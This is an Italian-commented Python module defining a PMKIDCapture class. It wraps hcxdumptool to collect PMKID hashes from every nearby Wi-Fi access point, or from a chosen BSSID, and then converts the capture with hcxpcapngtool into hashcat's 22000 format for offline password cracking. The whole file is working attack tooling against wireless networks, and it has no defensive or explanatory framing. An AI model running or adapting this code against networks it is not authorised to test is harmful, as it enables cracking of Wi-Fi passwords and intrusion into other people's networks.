"""
Cattura PMKID da AP che supportano WPA3 o roaming 802.11r.
"""

import subprocess
import os
import tempfile
import time


class PMKIDCapture:
    """Cattura hash PMKID usando hcxdumptool."""

    def __init__(self, interface):
        self.interface = interface
        self.process = None
        self.running = False
        self.output_file = None
        self.callback = None

    def start_capture(self, target_bssid=None, timeout=60, callback=None):
        """
        Avvia la cattura di PMKID.
        
        Args:
            target_bssid: BSSID specifico (None = tutti)
            timeout: Timeout in secondi
            callback: Callback per stato
        """
        self.callback = callback
        self.running = True
        
        self.output_file = os.path.join(
            tempfile.mkdtemp(prefix='pmkid_'),
            'pmkid_capture.pcapng'
        )
        
        cmd = [
            'hcxdumptool',
            '-o', self.output_file,
            '-i', self.interface,
            '--enable_status=1'
        ]
        
        if target_bssid:
            # Filtra per AP specifico
            filter_file = os.path.join(
                os.path.dirname(self.output_file),
                'filter.txt'
            )
            with open(filter_file, 'w') as f:
                f.write(target_bssid.replace(':', ''))
            cmd.extend(['--filterlist_ap', filter_file, '--filtermode=2'])
        
        self.process = subprocess.Popen(
            cmd,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        
        if self.callback:
            self.callback(f"Cattura PMKID avviata su {self.interface}")
        
        return self.output_file

    def stop_capture(self):
        """Ferma la cattura."""
        self.running = False
        if self.process:
            self.process.terminate()
            try:
                self.process.wait(timeout=10)
            except:
                self.process.kill()
        
        time.sleep(1)
        
        if self.output_file and os.path.exists(self.output_file):
            # Converti in hash formato hashcat
            hash_file = self.output_file.replace('.pcapng', '.22000')
            subprocess.run(
                ['hcxpcapngtool', '-o', hash_file, self.output_file],
                capture_output=True, timeout=30
            )
            
            if os.path.exists(hash_file):
                with open(hash_file, 'r') as f:
                    count = sum(1 for _ in f)
                if self.callback:
                    self.callback(f"Trovati {count} hash PMKID")
                return hash_file
        return None
